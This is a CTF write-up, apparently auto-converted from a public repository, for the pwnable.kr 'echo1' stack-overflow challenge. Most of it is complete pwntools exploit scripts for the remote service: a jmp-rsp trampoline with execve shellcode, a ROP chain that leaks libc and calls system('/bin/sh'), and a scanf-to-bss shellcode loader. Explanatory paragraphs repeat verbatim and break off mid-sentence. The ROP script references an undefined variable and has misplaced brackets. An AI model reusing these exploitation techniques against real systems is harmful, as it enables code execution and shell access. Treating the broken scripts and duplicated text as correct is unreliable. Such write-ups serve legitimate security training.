# pwnable.kr - echo1 - writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DCB26CB58E7C7CE9`
> Repository: bash-c/pwn_repo
> Original path: pwnable_echo1/wp.md
> Source: https://github.com/bash-c/pwn_repo/blob/871b9ed5a7e0152b70964f2d55e511bb80a76377/pwnable_echo1/wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

64位程序，没有开任何保护 IDA可以看出，在echo1这个函数里没有对s的长度进行检查，可以通过控制s触发栈溢出

## Concept

64位程序，没有开任何保护 IDA可以看出，在echo1这个函数里没有对s的长度进行检查，可以通过控制s触发栈溢出

## Objective

Reproduce the documented solution for pwnable.kr - echo1 - writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 漏洞分析
- ret2shellcode
- ret2shellcode (command 2)
- rop

## Tools

netcat, python, pwntools, gdb

## Phases

### analysis: 漏洞分析

64位程序，没有开任何保护 IDA可以看出，在echo1这个函数里没有对s的长度进行检查，可以通过控制s触发栈溢出

```c
__int64 echo1()
{
  char s; // [rsp+0h] [rbp-20h]

  (*((void (__fastcall **)(void *))o + 3))(o);  // greeting
  get_input(&s, 128LL);                         // buffer overflow
  puts(&s);
  (*((void (__fastcall **)(void *))o + 4))(o);  // byebye
  return 0LL;
}
```

**Expected:** pwnable_echo1 [master●●] check echo1 
echo1: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.24, BuildID[sha1]=fa367b7e8f66b68737a56333996d80f0d72e54ea, not stripped
[*] '/home/m4x/pwn_repo/pwnable_echo1/echo1'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE

### exploitation: ret2shellcode

有能控制的栈溢出，程序没有开NX，因此第一个想法就是用ret2shellcode了，但shellcode往哪写是个问题(可以通过nop滑梯爆破shellcode在栈上的地址，但实际尝试时太慢，就不说了)，固定的地址只有o和id两个全局变量，o又是malloc出来的，看起来只有id能联系上了。 但仔细观察，可控的只有id的前8个字节，8个字节是写不了shellcode的 调试也能看出只能控制id的前8个字节 整理一下目前的信息： 有arbitrary overflow的栈 有能控制的8个字节的全局变量 无NX和pie保护 不能直接ret2shellcode是因为不知道shellcode的地址，但我们知道id前8个字节的地址，这样就可以通过这8个字节当一个trampoline，跳到shellcode，我的思路是： 1. 控制id的前8个字节为"jmp rsp"(具体为什么是jmp rsp，通过调试可以清楚地显示) ───────────────────────────────────────────────────────────────[ DISASM ]────────────────

```c
__isoc99_scanf("%24s", name);
  v4 = o;
  *(_QWORD *)o = *(_QWORD *)name;
  v4[1] = *(_QWORD *)&name[8];
  v4[2] = *(_QWORD *)&name[16];
  id = *(_DWORD *)name;
```

### exploitation: ret2shellcode (command 2)

有能控制的栈溢出，程序没有开NX，因此第一个想法就是用ret2shellcode了，但shellcode往哪写是个问题(可以通过nop滑梯爆破shellcode在栈上的地址，但实际尝试时太慢，就不说了)，固定的地址只有o和id两个全局变量，o又是malloc出来的，看起来只有id能联系上了。 但仔细观察，可控的只有id的前8个字节，8个字节是写不了shellcode的 调试也能看出只能控制id的前8个字节 整理一下目前的信息： 有arbitrary overflow的栈 有能控制的8个字节的全局变量 无NX和pie保护 不能直接ret2shellcode是因为不知道shellcode的地址，但我们知道id前8个字节的地址，这样就可以通过这8个字节当一个trampoline，跳到shellcode，我的思路是： 1. 控制id的前8个字节为"jmp rsp"(具体为什么是jmp rsp，通过调试可以清楚地显示) ───────────────────────────────────────────────────────────────[ DISASM ]────────────────

```python
pwnable_echo1 [master●●] cat sc.py 
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
from time import sleep
import sys
context.arch = 'amd64'
context.os = 'linux'
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

elf = ELF("./echo1")
if sys.argv[1] == "l":
    context.log_level = "debug"
    # env = {'LD_PRELOAD': ''}
    # io = process("", env = env)
    io = process("./echo1")
    libc = elf.libc

else:
    io = remote("pwnable.kr", 9010)
    #  libc = ELF("")

def DEBUG(cmd = ""):
    raw_input("DEBUG: ")
    gdb.attach(io, cmd)

if __name__ == "__main__":
    io.sendlineafter(" : ", asm("jmp rsp"))
    #  DEBUG("b *echo1\nc")
    io.sendlineafter("> ", "1")
    sc = "\x50\x48\x31\xd2\x48\x31\xf6\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x54\x5f\xb0\x3b\x0f\x05"
    payload = fit({0x20 + 8: [elf.sym['id'], sc]})
    io.sendline(payload)
    
    io.interactive()
    io.close()
```

### analysis: rop

更进一步，如果程序关闭了NX，能不能通过rop解决 答案是肯定的，rop需要有合适的gadget，这里只需要有类似 pop rdi;ret的gadget来控制第一个参数即可leak出libc基址，进而返回到system("/bin/sh") 想法很美好，但找来找去也没有找到能控制rdi的gadget（如果你找到了，请务必告诉我），利用64位elf通用gadget(参考链接)偏移凑出的gadget也因为改变了rsp不能用 这时候再把目光放到控制id的8个字节上，看一下8个字节，我们能写多少指令 发现即使是控制4个寄存器的gadget，也只需5个字节，几乎可以满足任何需求了，有以下几种方法

```bash
pwndbg> x/3i 0x0000000000400b0f+1
   0x400b10 :	mov    edi,DWORD PTR [rsp+0x30]
   0x400b14 :	add    rsp,0x38
   0x400b18 :	ret
```

### analysis: rop (command 2)

更进一步，如果程序关闭了NX，能不能通过rop解决 答案是肯定的，rop需要有合适的gadget，这里只需要有类似 pop rdi;ret的gadget来控制第一个参数即可leak出libc基址，进而返回到system("/bin/sh") 想法很美好，但找来找去也没有找到能控制rdi的gadget（如果你找到了，请务必告诉我），利用64位elf通用gadget(参考链接)偏移凑出的gadget也因为改变了rsp不能用 这时候再把目光放到控制id的8个字节上，看一下8个字节，我们能写多少指令 发现即使是控制4个寄存器的gadget，也只需5个字节，几乎可以满足任何需求了，有以下几种方法

```bash
pwnable_echo1 [master●●] rasm2 -a x86 -b 64 "pop rdi;ret"
5fc3
pwnable_echo1 [master●●] rasm2 -a x86 -b 64 "pop rdi;pop rsi;ret"
5f5ec3
pwnable_echo1 [master●●] rasm2 -a x86 -b 64 "pop rdi;pop rsi;pop rdx;ret"
5f5e5ac3
pwnable_echo1 [master●●] rasm2 -a x86 -b 64 "pop rdi;pop rsi;pop rdx;pop rcx;ret"
5f5e5a59c3
```

### analysis: 基于 len(asm("pop rdi; ret")) < 8

只控制一个参数，可以先通过puts来leak出libc基址，然后再控制system的参数为/bin/sh即可

```python
pwnable_echo1 [master●●] cat rop.py 
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
from time import sleep
import sys
context.os = 'linux'
context.arch = 'amd64'
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

elf = ELF("./echo1")
if sys.argv[1] == "l":
    context.log_level = "debug"
    # env = {'LD_PRELOAD': ''}
    # io = process("", env = env)
    io = process("./echo1")
    libc = elf.libc

else:
    io = remote("pwnable.kr", 9010)
    #  libc = ELF("")

def DEBUG(cmd = ""):
    raw_input("DEBUG: ")
    gdb.attach(io, cmd)

if __name__ == "__main__":
    pr = asm('pop rdi;ret')
    io.sendlineafter(" : ", pppr)
    #  DEBUG("b *echo1\nc")
    io.sendlineafter("> ", "1")
    payload = flat([cyclic(0x20 + 8), elf.sym['id'], elf.got['puts'], elf.plt['puts']], elf.sym['echo1'])
    io.sendline(payload)
    libc.address = u64(io.recvuntil("\x7f")[-6: ].ljust(8, '\0')) - libc.sym['puts']
    success("libc.address -> {:#x}".format(libc.address))
    pause()

    payload = flat([cyclic(0x20 + 8), elf.sym['id'], next(libc.search("/bin/sh")), libc.sym['system']])
    io.sendline(payload)
    
    io.interactive()
    io.close()
```

### analysis: 基于 len(asm("pop rdi; pop rsi; ret")) < 8

控制两个参数，可以控制echo1返回到scanf("%s", bss)把shellcode读到一个固定地址上，然后再返回到该地址，需要注意的是通过scanf读入shellcode的话需要避免shellcode中出现bad char截断scanf(可以参考这道题)，幸运的是shellcraft生成的shellcode刚好满足条件

```python
pwnable_echo1 [master●●] cat pop2.py 
#!/usr/bin/env python
# -*- coding: utf-8 -*-
__Auther__ = 'M4x'

from pwn import *
from time import sleep
import sys
context.os = 'linux'
context.arch = 'amd64'
context.terminal = ["deepin-terminal", "-x", "sh", "-c"]

elf = ELF("./echo1")
if sys.argv[1] == "l":
    context.log_level = "debug"
    # env = {'LD_PRELOAD': ''}
    # io = process("", env = env)
    io = process("./echo1")
    libc = elf.libc

else:
    io = remote("pwnable.kr", 9010)
    #  libc = ELF("")

def DEBUG(cmd = ""):
    raw_input("DEBUG: ")
    gdb.attach(io, cmd)

if __name__ == "__main__":
    pppr = asm('pop rdi; pop rsi; ret')
    io.sendlineafter(" : ", pppr)
    #  DEBUG("b *echo1\nc")
    io.sendlineafter("> ", "1")
    payload = flat([cyclic(0x20 + 8), elf.sym['id'], next(elf.search("%s")), elf.bss(), elf.plt['__isoc99_scanf'], elf.bss()])
    io.sendline(payload)

    io.sendline(asm(shellcraft.execve("/bin/sh")))
    
    io.interactive()
    io.close()
```

## Source

- Repository: `bash-c/pwn_repo`
- Path: `pwnable_echo1/wp.md`
- Commit: `871b9ed5a7e0152b70964f2d55e511bb80a76377`
- URL: https://github.com/bash-c/pwn_repo/blob/871b9ed5a7e0152b70964f2d55e511bb80a76377/pwnable_echo1/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
